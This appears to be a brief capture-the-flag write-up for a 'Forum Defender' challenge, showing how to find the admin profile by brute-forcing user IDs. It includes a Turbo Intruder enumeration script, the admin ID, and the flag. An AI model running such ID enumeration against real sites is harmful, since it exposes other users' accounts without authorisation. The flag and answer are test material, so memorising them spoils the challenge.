# 🟢 Forum Defender\_Part\_1

<figure><img src="../../../.gitbook/assets/image (249).png" alt=""><figcaption></figcaption></figure>

1. Register a user and go to profile:

<figure><img src="../../../.gitbook/assets/image (250).png" alt=""><figcaption></figcaption></figure>

2. Use Turbo intruder or any brute forcing tool to get admin profile and 1st flag:

<figure><img src="../../../.gitbook/assets/image (251).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```
1337
```
{% endcode %}

{% code overflow="wrap" %}
```
CTF{y0ur_ID_is_mY_ID_n0w}
```
{% endcode %}

{% code overflow="wrap" %}
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           requestsPerConnection=100,
                           pipeline=False
                           )

    # Counts backward from 1800 down to 0
    for i in range(1800, -1, -1):
        userId = str(i)
        engine.queue(target.req, userId)


def handleResponse(req, interesting):
    # Exclude responses that contain "User Not Found"
    if "User Not Found" not in req.response:
        table.add(req)
```
{% endcode %}
